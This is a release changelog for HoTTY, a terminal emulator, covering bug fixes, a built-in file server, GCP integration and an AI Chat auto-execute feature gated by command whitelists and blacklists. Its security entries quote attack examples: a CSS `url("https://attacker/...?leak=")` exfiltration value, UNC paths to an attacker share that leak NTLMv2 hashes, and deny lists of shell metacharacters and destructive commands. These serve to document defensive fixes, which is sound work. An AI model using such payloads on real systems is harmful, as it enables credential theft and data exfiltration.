A maintenance release of bug fixes found in a codebase-wide review — most noticeably, serial connections now echo your typing without the occasional lag.

### Bug Fixes

- **Serial connections no longer lag while you type.** On a serial session, the read and write paths shared a single internal lock, so a keystroke could be held up waiting for the current read cycle to finish before being sent — adding up to ~100 ms of latency per character on an idle line. Reading and writing now use independent handles, so what you type is echoed without the stall.
- **Session logging now fails loudly instead of silently truncating.** If writing to a session log file failed mid-session (for example, the disk filled up or the log folder became unavailable), the error was silently ignored and the transcript was quietly cut short. Such a failure is now reported and logging for that session is stopped, so a log file is never left silently incomplete. In the unlikely event of a filename collision that couldn't be resolved, HoTTY now picks a unique name rather than risk overwriting an existing log.
- **Fixed an event-listener leak in the File Server and Ping Monitor panes.** Repeatedly opening and closing these panes could leave stale background event subscriptions behind; they are now always cleaned up when the pane closes.
- **Accepting a changed SSH host key is now recorded atomically.** When you accept and remember a host whose key has changed (on a direct or jump-host connection), the old and new entries are written in a single update. Previously there was a brief window in which a second, simultaneous connection to the same host could see the key as missing and prompt you again unnecessarily.

## v2.0.7-beta4

A fix for the File Server added in beta3: it now stops when you close its tab.

### Bug Fixes

- **The File Server now stops when its tab is closed.** Previously, closing a File Server tab left the TFTP and SFTP servers running in the background with their ports still bound (so a later restart on the same port could fail). The servers now shut down and release their ports as soon as the tab is closed — the File Server runs only while its tab is open.

## v2.0.7-beta3

A built-in **File Server** for pushing firmware and config images to network gear over the LAN — start a TFTP and/or SFTP server pointed at a folder you choose, and a Cisco-style device can `copy tftp:` / `copy scp:` straight from your machine.

### New Features

- **Built-in File Server (TFTP + SFTP) for firmware uploads.** A new **File Server** pane (tab bar → Features → "File Server") runs an in-app **TFTP** server (UDP, default port 69 — the classic Cisco IOS `copy tftp: flash:` method) and an **SFTP** server (SSH-based, default port 2222, username/password authentication) over a folder you select, so routers, switches and other LAN devices can download or upload firmware/config images directly. Serving is read-only by default (toggle **Allow uploads** per protocol for device→PC transfers); every request is confined to the chosen folder (path traversal, symlink escapes and sensitive system-path access are blocked); the SFTP host key is generated automatically and stored encrypted; and a live transfer log shows each client, file and direction. If **Windows Firewall** is blocking inbound connections, the pane says so and offers a one-click **Allow through firewall** (requires administrator). The feature can be turned off in **Settings → Features**.

## v2.0.7-beta2

HoTTY's interface is now multilingual. A new **Display language** selector in **Settings → General** switches the entire UI between eight languages, instantly and without a restart.

### New Features

- **The HoTTY interface is now available in 8 languages.** A new **Display language** selector in **Settings → General** switches the entire UI — menus, tabs, dialogs, settings, the AI chat panel, and in-app help — between **English, 日本語 (Japanese), 简体中文 (Simplified Chinese), 繁體中文 (Traditional Chinese), 한국어 (Korean), Русский (Russian), Español (Spanish), and Français (French)**. The change applies instantly with no restart, and your choice is remembered across launches. English remains the default, so existing installs are unaffected until you choose another language. (The AI's response language is configured separately in the AI chat panel and is unchanged by this setting.)

## v2.0.7-beta1

A security-focused beta that hardens HoTTY's dependency supply chain against the recent wave of compromised-package attacks. There are no changes to in-app behavior — this release strengthens the integrity of the build and dependency pipeline that produces the installer.

### Security

- **Dependency supply-chain hardening.** Builds now install strictly from verified lockfiles with cryptographic integrity checking, the public package registries are pinned (guarding against dependency-confusion swaps), and dependency updates are held for a multi-day cooldown before adoption — so a maliciously published version is not pulled in before it is detected and removed. Every release, and every push via CI, is now gated on npm registry-signature verification (`npm audit signatures`) plus a `cargo-deny` audit covering security advisories, crate sources, and licenses.

## v2.0.6

The v2.0.6 stable release, consolidating the v2.0.6 beta series. The headline is a new AI Chat command-safety model: auto-execution of AI-suggested commands is now gated by an explicit, fully user-managed **Whitelist / Blacklist + AI** classifier, and every command shows how it was judged. It also makes a leading `sleep` in an AI command wait client-side instead of on the device, and extends command-safety classification to Claude models on Vertex AI.

### New Features

- **Command safety is decided by a Whitelist, a Blacklist, and the AI — all configurable.** When Auto-execute is on, each AI-suggested command runs through three layers: the **Blacklist** is checked first (a match never auto-runs — a manual Run is still offered), the **Whitelist** auto-runs obvious read-only commands, and anything in between is sent to the AI, which judges whether the command changes configuration/state — only commands it judges read-only with enough confidence auto-run; everything else waits for confirmation. Both lists are fully editable in **Settings → AI → Command Execution**: a single word matches a base command (e.g. `docker` matches any docker command), and an entry with spaces matches as a substring (e.g. `rm -rf`, `git push`); each list has a **Reset to defaults** button. You can pick the strategy (Static / AI / **Hybrid**, the default) and the AI confidence threshold there too. This replaces the previous fixed safe-command list.
- **Every command shows how it was judged.** Each execute block now displays a per-command verdict — Whitelisted, AI verdict (with confidence), Blacklisted, or "needs confirmation" — with the reason, so an auto-run (or a withheld one) is never a mystery.
- **A leading `sleep` in an AI command now waits client-side instead of on the device.** When the AI issues a command that begins with `sleep N` (e.g. `sleep 120 && validate`), HoTTY now waits those N seconds locally and runs any chained command afterward, rather than sending the `sleep` to the terminal. Because a `sleep` on the device produces no output, the per-command **device-response idle timeout** would otherwise mis-fire during the wait and the AI would proceed prematurely; running the wait in HoTTY keeps the timing honest. The execute block shows a live **"⏳ Waiting Ns…"** countdown while the delay runs. Two new options live in **Settings → AI**: a toggle (on by default) and a **maximum delay** cap (default 900 s / 15 min — longer sleeps are clamped and noted; 0 = no cap).

### Improvements

- **Existing installs are migrated to the Hybrid classifier.** On upgrade, your previous custom safe commands are folded into the editable Whitelist, the Blacklist is seeded with sensible destructive-command defaults, and the strategy is set to Hybrid so AI judgment is available out of the box. You can change any of this in Settings.
- **Command-safety classification now works with Claude models on Vertex AI.** When the Hybrid / AI classifier sends a command to the model for an auto-execute verdict, Anthropic (Claude) models hosted on Vertex AI are now supported — previously only Google (Gemini) Vertex models could classify, and selecting a Claude-on-Vertex model made the classifier fall back to manual execution. Auto-execute-safe now behaves the same regardless of which Vertex model family you use.

## v2.0.6-beta2

A follow-up to beta1 that fixes how AI-issued `sleep` commands interact with the device-response timeout, and extends command-safety classification to Claude models on Vertex AI.

### New Features

- **A leading `sleep` in an AI command now waits client-side instead of on the device.** When the AI issues a command that begins with `sleep N` (e.g. `sleep 120 && validate`), HoTTY now waits those N seconds locally and runs any chained command afterward, rather than sending the `sleep` to the terminal. Because a `sleep` on the device produces no output, the per-command **device-response idle timeout** would otherwise mis-fire during the wait and the AI would proceed prematurely; running the wait in HoTTY keeps the timing honest. The execute block shows a live **"⏳ Waiting Ns…"** countdown while the delay runs. Two new options live in **Settings → AI**: a toggle (on by default) and a **maximum delay** cap (default 900 s / 15 min — longer sleeps are clamped and noted; 0 = no cap).

### Improvements

- **Command-safety classification now works with Claude models on Vertex AI.** When the Hybrid / AI classifier sends a command to the model for an auto-execute verdict, Anthropic (Claude) models hosted on Vertex AI are now supported — previously only Google (Gemini) Vertex models could classify, and selecting a Claude-on-Vertex model made the classifier fall back to manual execution. Auto-execute-safe now behaves the same regardless of which Vertex model family you use.

## v2.0.6-beta1

An AI Chat safety release: auto-execution of AI-suggested commands is now decided by an explicit, fully user-managed **Whitelist / Blacklist + AI** model, and every command shows how it was judged.

### New Features

- **Command safety is decided by a Whitelist, a Blacklist, and the AI — all configurable.** When Auto-execute is on, each AI-suggested command runs through three layers: the **Blacklist** is checked first (a match never auto-runs — a manual Run is still offered), the **Whitelist** auto-runs obvious read-only commands, and anything in between is sent to the AI, which judges whether the command changes configuration/state — only commands it judges read-only with enough confidence auto-run; everything else waits for confirmation. Both lists are fully editable in **Settings → AI → Command Execution**: a single word matches a base command (e.g. `docker` matches any docker command), and an entry with spaces matches as a substring (e.g. `rm -rf`, `git push`); each list has a **Reset to defaults** button. You can pick the strategy (Static / AI / **Hybrid**, the default) and the AI confidence threshold there too. This replaces the previous fixed safe-command list.
- **Every command shows how it was judged.** Each execute block now displays a per-command verdict — Whitelisted, AI verdict (with confidence), Blacklisted, or "needs confirmation" — with the reason, so an auto-run (or a withheld one) is never a mystery.

### Improvements

- **Existing installs are migrated to the Hybrid classifier.** On upgrade, your previous custom safe commands are folded into the editable Whitelist, the Blacklist is seeded with sensible destructive-command defaults, and the strategy is set to Hybrid so AI judgment is available out of the box. You can change any of this in Settings.

## v2.0.5

A small quality-of-life release: you can now move keyboard focus between panes without reaching for the mouse.

### New Features

- **Switch focus between panes from the keyboard.** `Ctrl+Tab` moves focus to the next pane and `Ctrl+Shift+Tab` to the previous one, cycling through every visible pane — grid cells first (in row-major order), then any visible sidebar panes. Previously the active pane could only be changed by clicking it. Because `Ctrl+Tab` cannot be encoded into the terminal byte stream, the shortcut never steals a keybinding from the shell, vim, tmux, or anything else running inside the pane.

## v2.0.4

A focused AI Chat release: the **Network Expert** persona now preps the device on its own. When such a chat is linked to a live terminal, HoTTY runs the persona's mandatory start-of-session protocol (identify the device, then disable paging) automatically — you no longer have to send a throwaway first message to get the session ready.

### New Features

- **Network Expert chats run their start-of-session protocol automatically.** When an AI Chat using the Network Expert persona is linked to a live terminal, HoTTY now kicks off the persona's mandatory prep — identify the device, then disable paging — on its own, so the response loop is ready before you ask anything (previously the protocol only ran once you sent a first message). The behavior is reconnect- and device-aware: switching the linked terminal to a *different* device first starts a fresh chat — clearing the old conversation and its backend history so the previous device's output can't bleed into the new context — and then re-runs the full prep, while a *reconnect to the same device* mid-conversation injects only a lightweight paging re-disable and keeps your conversation intact. A chat you have already typed into on a device HoTTY never managed is never hijacked.

## v2.0.3

The v2.0.3 stable release, consolidating the v2.0.3 beta series. Beyond the beta changes it adds **automatic re-linking of AI Chat tabs to a reconnected terminal**, clearer in-UI handling when a watched terminal has dropped, and a round of AI Chat streaming / auto-execute reliability fixes.

### New Features

- **AI Chat tabs re-link automatically to a reconnected terminal.** When a watched terminal disconnects, its AI Chat tab keeps a config-derived identity of the target (protocol + destination), and as soon as a terminal reconnects to that same target — a reconnect mints a brand-new session id — the orphaned tab re-links to it on its own, so the conversation keeps working without pressing **Watch** again. Re-linking happens only on an unambiguous match (exactly one reconnected session and one orphaned tab share the target identity); ambiguous same-target situations are left for you to resolve manually.

### Improvements

- **AI Chat shows when its linked terminal isn't connected.** The linked-terminal chip and each message's **Target:** label now turn amber and read "(disconnected)" while the watched session is dropped, reconnecting, or gone, with a tooltip explaining to reconnect the terminal and press **Watch** to re-link. Previously the link always looked healthy even when commands couldn't reach the terminal.
- **Pressing Watch after a reconnect relinks the current tab in place.** If the active tab still points at a dead session, toggling **Watch** on the reconnected terminal now relinks that tab (dropping the stale watch buffer) instead of opening a second tab still aimed at the dead session.
- **A dead or half-open SSH peer is now detected deterministically.** SSH keepalives are bounded by an explicit unanswered-probe limit, so a silently dropped or zombie connection surfaces as *disconnected* within a bounded window after it goes quiet instead of hanging — which is also what lets the UI and the AI Chat auto-rebind react to the drop.
- **`screen-length` is recognised as a read-only command** in Auto-execute-safe mode, so a paging-control line like `screen-length 0 temporary` on Huawei / H3C devices runs without manual confirmation.

### Bug Fixes

- **Running a command into a disconnected linked terminal no longer silently fails.** After an SSH drop and reconnect where the chat still looked linked, clicking **Run in Terminal** (or an auto-execute) sent the command to a session the backend no longer had and the error was swallowed — nothing ran and the AI waited indefinitely. The send is now guarded on both sides: a stale link suppresses auto-execute (leaving a manual **Run** button), and any attempt posts a clear "the linked terminal is not connected — reconnect and press Watch" result that the model can read.

- **AI Chat code blocks no longer overlap while a response streams.** A CSS rule forced every `<pre>` inside a streaming message to render inline, collapsing multi-line code blocks into overlapping text until the response finished (they self-corrected only once committed). Code blocks now stay block-level throughout streaming.
- **The execute-command block no longer garbles mid-stream.** While a response was still streaming, the ` ```execute ` block could render with corrupted, misaligned indentation: message parts were keyed by array position, so a given slot flipped between markdown (injected HTML) and execute (React children) content as more tokens arrived, leaving stale injected DOM. Parts now carry stable, kind-discriminated keys so React remounts cleanly on a flip, a trailing unclosed `execute` fence is recognised as a pending block mid-stream, and command lines no longer wrap.
- **AI Chat no longer hangs with the input locked after a stalled stream.** If a streamed response stalled after a chunk (a dropped completion signal or a hung provider), the 3-minute idle watchdog was being torn down and re-subscribed on every chunk — wiping the idle timer that chunk had just armed — so the timeout never fired and the chat stayed locked (only **Stop** recovered). The watchdog now subscribes once per pane, and a separate hard-cap timer cancels a stream that runs on endlessly without ever completing.
- **The AI per-command idle timeout now fires on a silent device.** A command whose device returned zero bytes (a dead or hung session, suppressed echo, or dropped connection) never tripped the "no response from device for N seconds" idle timeout and instead waited out the full 30-minute safety cap — exactly the silent-hang case the idle timeout exists for. The idle timeout no longer requires any output, so a silent device now times out promptly.
- **The first auto-executed command after a New chat is no longer suppressed.** Starting a **New chat** cleared the visible messages but kept the pane's auto-execute dedup guard and badge set. Because message indices restart at 0, the AI's first command in the new conversation regenerated the same key as the previous chat and was silently treated as a duplicate — it never reached the terminal and started no poll or idle timeout, yet a stale "Auto-executed" badge still showed. Both structures are now tracked per tab and reset when you start a New chat.

## v2.0.3-beta8

A GCP-pane release. Browsing your Compute Engine instances is now noticeably faster: discovery has been rebuilt on Google's REST APIs (Cloud Resource Manager + Compute `aggregatedList`) instead of spawning one `gcloud` subprocess per query — it fetches a single OAuth token per refresh and probes many projects concurrently, with an automatic fall back to the `gcloud` CLI if the REST path is unavailable. The pane also gains a **search box** to filter projects and instances as you type, and it now shows the **last-known list instantly on launch** while revalidating in the background. Two security hardening items round out the release: new host-tree (`.htree`) exports use the memory-hard **Argon2id** key-derivation function, and the `gcloud` argument guard now rejects the full set of shell metacharacters.

### New Features

- **Search box in the GCP pane.** A search field at the top of the GCP instances pane filters the list by project or instance name as you type. Matching is case-insensitive and spans both project names and instance names — a project stays visible if its own name matches or any of its instances do. A **×** button clears the query, and your last search text is remembered across sessions. The filter runs after the IAP-access gate, so it only ever surfaces instances you are allowed to connect to.

### Improvements

- **GCP projects and instances load instantly on launch.** The discovery snapshot (projects, instances, and IAP-access flags — no secrets) is now persisted to disk per user and reloaded on startup, so the pane shows your last-known list immediately instead of starting empty. If that snapshot is older than 10 minutes it is revalidated in the background (stale-while-revalidate), so you see data right away while it quietly refreshes. A fresh in-memory snapshot from a recent refresh is reused as-is and still requires an explicit **Refresh** to re-query.

### Performance

- **GCP discovery is substantially faster via Google's REST APIs.** Listing projects and instances and probing IAP / OS Login permissions previously spawned a separate `gcloud` (Python) subprocess for every call, which dominated refresh time for users with many projects. HoTTY now talks to the Cloud Resource Manager and Compute `aggregatedList` REST endpoints directly, fetching one OAuth access token per refresh (via `gcloud auth print-access-token`) and reusing it across every call, with the per-project work running at higher concurrency. Result ordering and the friendly error messages are identical to the old CLI path, and HoTTY automatically falls back to the `gcloud` CLI if the REST backend is unavailable.

### Security

- **New host-tree exports use Argon2id key derivation.** Encrypted `.htree` exports are portable, password-protected files, so their key-derivation strength directly governs offline brute-force resistance. New exports now derive their AES-256-GCM key with **Argon2id** (memory-hard: 64 MiB, 3 passes) instead of PBKDF2-HMAC-SHA256, and carry a format version so the scheme can evolve. Existing `.htree` files written by older builds still import unchanged — the previous PBKDF2 reader is retained solely for backward compatibility.
- **The `gcloud` argument guard now rejects all shell metacharacters.** The guard protecting the `gcloud.cmd` invocation (spawned via `cmd.exe`) previously rejected only the double-quote character. It now rejects the full BatBadBut set — `"`, `%`, `^`, `&`, `|`, `<`, `>`, and newlines — as defense-in-depth against argument / command injection through a `.cmd` batch file. Every GCP identifier reaching this path is already validated upstream, so this hardens a path with no known exploit. Follow-up to the argument-quoting guard added in beta4 and re-hardened in beta7.

## v2.0.3-beta7

A backend-and-frontend bug-fix release with two GCP IAP security follow-ups. The fixes span **connection reliability** (an SSH keepalive that never actually pinged, a Telnet socket leaked on disconnect, and GCP IAP key generation that failed for non-default OpenSSH installs), the **AI layer** (mid-stream / HTTP errors that corrupted chat history, Vertex AI failures mislabelled `API error 0`, and a Japanese-first-run language-selector bug), and several **credential / save-path correctness** issues (saved SSH key passphrases, edited passphrases served stale on reconnect, text-editor save ordering, and GCP instance action state). SSH disconnect is now immediate. The two security items extend the existing credential-environment scrubbing to the IAP tunnel's `gcloud` subprocess and harden the `gcloud` argument-quoting guard in release builds.

### Performance

- **SSH disconnect is now immediate.** Disconnecting an SSH session previously left the background reader task parked until a fixed drain timeout (~1.5 s) elapsed and it was force-aborted — the keepalive rework had removed the signal the reader used to wait on. The reader is now wired to a `CancellationToken` via `tokio::select!`, so `disconnect()` stops it at once and the teardown is race-free (the old `Notify`-based path had a lost-wakeup race). Closing or dropping an SSH tab no longer carries that tail latency.

### Bug Fixes

- **SSH keepalive now actually keeps idle sessions alive.** The keepalive task only ticked an internal timer and never sent anything on the wire, so idle SSH sessions were still dropped by the server even with a keepalive interval configured. HoTTY now uses russh's native `keepalive_interval`, which emits `keepalive@openssh.com` global requests — the same mechanism as OpenSSH's `ServerAliveInterval` — and the dead task was removed.
- **Telnet sessions no longer leak a socket on disconnect.** The Telnet disconnect path used a 200 ms timeout that logged "aborting" but never actually aborted the reader task, detaching it and leaking the underlying socket. It now matches the other protocols: wait up to 1500 ms, then `abort()` the handle.
- **AI provider errors no longer corrupt the chat history.** On a mid-stream failure or an HTTP error, HoTTY kept the unanswered user message and appended a partial/empty assistant turn (and emitted a duplicate "done"), corrupting the conversation for providers that require strict user/assistant alternation (Vertex AI, Anthropic) — the next message would then fail. All providers now share one policy: on a hard error the unanswered user message is dropped; on normal completion or cancellation the assistant turn is kept and closed cleanly.
- **Vertex AI errors now report the real HTTP status.** Vertex AI (and the Anthropic-on-Vertex path) reported every failure as `API error 0` because the response body was consumed before the status code was read. The status is now captured first, so the actual code appears in the error message.
- **AI chat response language fixed on Japanese first run.** The default response-language value `日本語` never matched the `Japanese` `<option>`, so the selector came up unselected on a Japanese first launch; and choosing `Auto` injected a literal "You MUST answer in Auto." line into the prompt. A shared `languageDirective()` helper now backs both the settings effect and the Ask-AI flow (English / Auto add no directive), the default is `Japanese`, and any stored `日本語` value is migrated.
- **Saved SSH key passphrases now work when connecting.** When dialing a saved host, the New Session dialog resolved the username and password from the decrypted credential cache but not the private-key passphrase, so an encrypted passphrase was handed to the backend verbatim and key authentication failed. All three credentials are now resolved together.
- **Editing a host's key passphrase is reflected on the next reconnect.** The decrypted-credential cache refreshed the username and password when you edited a saved host, but not the private-key passphrase, so a freshly-edited passphrase could be served stale on reconnect. The passphrase is now cached symmetrically with the other two credentials.
- **A failed text-editor save no longer mis-points the tab.** **Save** committed the tab's file path before the write completed, so if the write failed the tab was left pointing at a path that was never written. The path is now recorded only after the bytes land (matching **Save As**).
- **GCP instance actions no longer clobber each other's state.** Issuing overlapping start/stop actions on the same instance could let a superseded action's cleanup clear the successor's pending / live / error state. Tracker cleanup is now ownership-aware — only the current owner commits its snapshot and retracts state.
- **GCP IAP key generation no longer fails for non-default OpenSSH installs.** The `ssh-keygen.exe` lookup skipped the `PATH` scan on Windows (unlike the `ssh.exe` lookup), so an OpenSSH install outside the well-known location resolved `ssh.exe` but not `ssh-keygen.exe`, and key generation failed. Both now use the same `PATH`-aware executable finder.

### Security

- **GCP IAP tunnel: the `gcloud` subprocess no longer inherits credential-bearing environment variables.** The IAP-tunnel `gcloud` runner inherited the full, unscrubbed parent environment, while the other `gcloud` code path already cleared it and applied a sanitized allowlist. Both surfaces now share one policy (`env_clear()` + `sanitized_env()`), so the same credential carriers (API keys, tokens, `SSH_AUTH_SOCK`, session pointers, etc.) are filtered for every `gcloud` invocation. This extends the credential-environment scrubbing introduced in beta5 to the surface that had been missed.
- **GCP IAP: a `gcloud` command with a quote in its arguments is now rejected in all builds.** The guard against a `"` appearing in a `gcloud` argument vector previously only fired as a `debug_assert!` and then ran the mangled command anyway in release builds. It now hard-fails with an `InvalidConfig` error in every build profile. Follow-up to the argument-quoting guard added in beta4.

## v2.0.3-beta6

A host-tree-ergonomics release with two security follow-ups. The headline change closes a long-standing papercut: an **ad-hoc connection started from "New Connection" can now be saved to the host tree** without having to retype every field into the host-tree form. The save dialog presents the host-tree folders as a **selectable tree view** with **+ New Folder** built in, so you can pick a destination folder — or create one (nested if you like) — without leaving the dialog. A dedicated **🆕 New Connection** row at the top of the host tree replaces the previous "deselect the current host" step when you want to dial a fresh ad-hoc target. Two UNC-path security follow-ups (the ones missed in beta5's broader UNC sweep) round out the release.

### New Features

- **Save an ad-hoc session to the Host Tree from the tab.** Right-click any SSH or Telnet session tab and choose **Save to Host Tree…** to keep the connection for later. The save dialog shows your existing host-tree folders as a tree, with **(Root)** preselected at the top — click any folder to drop the new host there. The name field is pre-filled from the session's display name. SSH **private key path** and **passphrase** are persisted on the saved entry alongside username / password / jumpbox setup, so double-clicking the saved host later re-dials with the same auth setup. The right-click menu only appears for SSH and Telnet tabs (Serial / WSL / Local / GCP IAP are not target protocols for this flow).
- **Create folders directly inside the Save to Host Tree dialog.** The save dialog has a **+ New Folder** button below the folder tree. Click it, type a name, hit Enter, and a folder is created as a child of the currently-selected folder (or at the tree root if **(Root)** is selected). The new folder is highlighted and auto-becomes the destination, so you can save the host into it immediately. Repeat the flow to build a nested path (`Production / EU / DB` in three clicks) without ever leaving the dialog — previously you had to cancel out, switch to the host tree, build the folder there, and re-open the save flow.
- **🆕 New Connection row at the top of the Host Tree.** A dedicated row above the saved hosts starts a fresh ad-hoc connection — it clears the protocol form on the right of the **New Session** dialog so you can dial a one-off target without first deselecting a saved host. Clicking the row also clears the selection in the tree, so the form switches from "edit saved host" mode to "new connection" mode in one click. The previous workflow (open the dialog, then explicitly click an empty area of the tree to deselect) is gone.

### Improvements

- **Saved hosts appear in the dialog immediately, not after a restart.** Two unrelated `useHostManager()` callers (the Save to Host Tree dialog and the New Session host tree) each held their own copy of the tree state via independent `useState`. Saving a new host from the dialog wrote to `localStorage` and DPAPI-encrypted the entry, but the New Session dialog kept its stale in-memory copy and only refreshed when the whole app restarted. The hook now publishes tree updates through a small module-level subscriber, so every live `useHostManager()` instance receives the change synchronously and the new host is visible the next time the New Session dialog opens (or, if it's already open, immediately). The fix also covers the SSH private-key-passphrase field — it is now DPAPI-encrypted on disk alongside the password (`privateKeyPath` is left as plain text because it is a filesystem path, not a secret).

### Security

- **Vertex AI service-account key file path now rejects UNC / network paths.** A renderer-supplied `keyFilePath` like `\\attacker\share\key.json` would reach `Path::canonicalize()` before the approved-set check. On Windows, `canonicalize()` performs SMB resolution as a side effect — which means the auth flow leaks an NTLMv2 hash to the attacker-controlled UNC before the request is rejected. Both `validate_service_account_key` (the Tauri command path) and the `VertexAIProvider` auth-start path now reject `\\…` and `//…` prefixes up front, before any path resolution. Same defence as the SSH/Jumpbox UNC fix in beta5; this closes the Vertex AI side of the same class.
- **Local shell custom shell path now rejects UNC / network paths.** The **Local** session protocol lets users override the shell binary path via `shell_path` (a settings-time override, not a hot path). A UNC value like `\\attacker\share\evil.exe` would be handed to `portable_pty::CommandBuilder`, and the spawn would trigger SMB authentication against the attacker host before the binary was fetched — same NTLMv2 hash leak as the SSH key case. `LocalConfig::resolve_shell_path()` now refuses `\\…` / `//…` paths with `shell_path cannot be a UNC/network path`. Legitimate cases (local installations of cmd.exe / PowerShell / pwsh / Git Bash) are unaffected because the default resolution path looks up known binary locations, not user-typed paths.

## v2.0.3-beta5

A bug-fix-and-hardening release. The headline change fixes a long-standing **paste bug on Windows**: pasted multi-line text was producing an extra blank line between every row because the clipboard's CRLF was being forwarded to the remote shell unchanged. Three security hardening items round out the release — all defence-in-depth, none with a known active exploit — covering custom-theme JSON, SSH private-key paths, and the credential-environment filter applied to spawned `gcloud` / `wsl.exe` / local-shell child processes.

### Bug Fixes

- **Pasted text no longer gains a blank line between rows.** On Windows the system clipboard stores line breaks as CRLF (`\r\n`). When you confirmed a paste in HoTTY, the bytes were forwarded to the remote shell verbatim — the shell processed `\r` as Enter (executing the line) and then echoed the trailing `\n` as a literal newline, producing a visible blank row below each pasted line. The paste path now normalises `\r\n` and bare `\n` to a single `\r` before sending (matching xterm.js's own `prepareTextForTerminal()` behaviour), so a copied 10-line snippet pastes as 10 rows instead of 19. Standalone `\r` is left intact for environments that need it. The xterm.js built-in paste handler is intentionally suppressed so the Paste Confirmation modal can intercept first; this fix restores the normalisation step that the bypass removed.

### Security

- **Custom theme JSON values are now sanitised against CSS injection / external-resource exfiltration.** The `save_custom_theme` Tauri command previously validated only the length of theme-variable values (≤500 chars). A maliciously crafted theme JSON imported into `%APPDATA%/com.hotty.terminal/themes/` could set a variable value to, e.g., `url("https://attacker/x?leak=…")`; when the frontend later consumed that variable in a stylesheet rule (`background-image: var(--bg-primary)`), the browser would fetch the attacker URL and exfiltrate by request side-channel. The backend now rejects any theme value containing `url(`, `;`, `{`, `}`, `<`, `>`, or newline characters, and applies the same check to the four terminal colour values. The frontend `setProperty('--name', value)` path already discards structurally-malformed values, so the key side of the attack was never viable; this closes the value side.
- **SSH and Jumpbox private-key paths now reject UNC / network paths.** A renderer-supplied `private_key_path` like `\\attacker\share\probe` would cause `russh::keys::load_secret_key()` to issue an SMB read against the attacker-controlled UNC, which on Windows hands over an NTLMv2 hash that can be relayed elsewhere. Both `services::ssh::try_authenticate()` and `services::jumpbox::authenticate_jumpbox()` now refuse `\\…`, `//…`, and Win32 verbatim-UNC `\\?\UNC\…` paths before calling `load_secret_key`, returning `Private key path cannot be a UNC/network path` (or `Jumpbox: …` for the jumpbox hop) in the auth-failed toast. Legitimate UNC-stored keys can be copied to a local path; the security benefit on Windows outweighs the edge case.
- **Sensitive-environment filter for `gcloud` / `wsl.exe` / local shells now catches several more credential carriers.** The pattern list used to filter the parent process environment before inheriting it into spawned children (`gcloud`, `wsl.exe`, the local shell process) previously matched `API_KEY`, `SECRET`, `TOKEN`, `PASSWORD`, `PASSWD`, `CREDENTIAL`, `PRIVATE_KEY`, `ACCESS_KEY`. It now also matches `AUTH` (so `SSH_AUTH_SOCK` is filtered — important because inheriting it into `wsl.exe` gives the WSL user the host SSH agent), `SESSION` (so 1Password's `OP_SESSION_*` and similar session pointers are filtered), `PASSPHRASE`, and the explicit names `AWS_PROFILE` and `KUBECONFIG` (which are themselves pointers to credential files on disk). The three previously-duplicated copies of this filter across `gcloud_iap.rs`, `local.rs`, and `wsl.rs` are now backed by a single shared helper, so future additions only need to be made in one place.

## v2.0.3-beta4

A focused polish-and-fix release. The headline change rewrites the **SSH / Telnet / Jumpbox connection-failure messages** from raw library text (`connection failed: example.com:22: failed to lookup address information: ...`) into short, plain-English labels (`Host not found`, `Wrong passphrase for private key`, `Jumpbox: Connection refused`, …). The **GCP Instances pane** gains an IAM-aware filter that hides VMs you have no IAP tunnel permission for. A regression in the OS Login metadata probe — embedded `"` in the gcloud projection broke `cmd.exe`'s quoting and surfaced as `'C:\…\Google\Cloud' is not recognized` for some users on beta2 / beta3 — is fixed, and the same probe now also handles org-level OS Login enforcement correctly.

### New Features

- **GCP Instances pane: IAM-aware filter.** During Refresh, HoTTY now probes `iap.tunnelInstances.accessViaIAP` and `compute.instances.osLogin` at the project level (and, when project-level IAP is denied, also at the instance level) via `gcloud projects test-iam-permissions` / `gcloud compute instances test-iam-permissions`. VMs without IAP-tunnel permission are hidden by default, and a **🔒 counter button** in the pane header lets you toggle them back on. Instances without OS Login permission stay visible (SSH may still work via metadata SSH keys) but display a **🔑 warning glyph**. When the IAM probe itself fails (network blip, deleted project) the instance stays visible so accessible VMs are never hidden by accident. The "show hidden" toggle persists across launches via `localStorage`.

### Improvements

- **Plain-English SSH / Telnet / Jumpbox connection errors.** Connection-failure toasts now show short, human-friendly labels in place of the raw `russh` / `std::io::Error` text. Examples:

  | Before | After |
  | --- | --- |
  | `connection failed: example.com:22: failed to lookup address information: ...` | `Host not found` |
  | `connection failed: example.com:22: Connection refused (os error 10061)` | `Connection refused` |
  | `connection failed: example.com:22: timed out after 15s` | `Connection timed out (15s)` |
  | `connection failed: no common kex algorithms` | `No common kex algorithm with server` |
  | `authentication failed: all authentication methods failed` | `Authentication failed` |
  | `authentication failed: password: Disconnect ServiceNotAvailable` | `Password authentication failed` |
  | `authentication failed: load key failed: ... bad decrypt ...` | `Wrong passphrase for private key` |
  | `connection failed: ssh-over-jumpbox: timed out after 15s` | `Target connection timed out via jumpbox (15s)` |

  Failures on the jumpbox hop are tagged `Jumpbox: …` so you can tell which hop dropped the connection. The raw underlying error string is still written to the debug log file for diagnostics — only the toast text changes.
- **gcloud OS Login detection now respects org-level enforcement.** Previously, when neither the instance metadata nor the project metadata had `enable-oslogin=TRUE`, HoTTY would fall straight back to the local Windows username. That broke IAP connections in GCP organizations that enforce OS Login via the `constraints/compute.requireOsLogin` policy (typical for enterprise tenants), where the per-resource flag is never written. HoTTY now also probes the active account's POSIX profile in this case and uses the OS Login username when one exists, mirroring `gcloud compute ssh`'s own resolution order. Only when no POSIX profile is found does it fall back to the local username.
- **Shorter "Compute Engine API not enabled" message** (follow-up to beta3). The error that appears under a project row in the GCP Instances pane when the Compute Engine API is disabled has been further trimmed to just `Compute Engine API is not enabled.`. The previously-included `gcloud services enable compute.googleapis.com --project=…` command is dropped from the visible message; the full gcloud stderr (including that command) is still captured in the debug log if you want to copy / paste it.

### Bug Fixes

- **gcloud OS Login probe no longer fails with `'C:\…\Google\Cloud' is not recognized`.** The metadata describe call that beta2 added for OS Login detection used `--format=value("...filter("key:enable-oslogin")...")`, embedding `"` characters in the argument vector. Because `gcloud` ships on Windows as `gcloud.cmd` and Rust's standard library spawns `.cmd` files via `cmd.exe`, the cmd.exe "3-or-more `"` rule" stripped the outer quotes around the program path and gcloud failed before it ever ran. The probe now uses `--format=json(metadata.items)` (no embedded quotes) and parses the result with `serde_json`; a regression-guarded debug assertion in `run_gcloud_capture` rejects any future arg vector that contains `"` so the issue cannot return.

## v2.0.3-beta3

A small UI polish release. The headline change tidies up the **New Session** dialog so the **Hosts** and **GCP** tabs have matching widths and the Hosts tab clearly encloses both the host tree and the protocol form. A separate tweak shortens an over-long error string that appeared when GCP Discovery encountered projects without the Compute Engine API enabled.

### Improvements

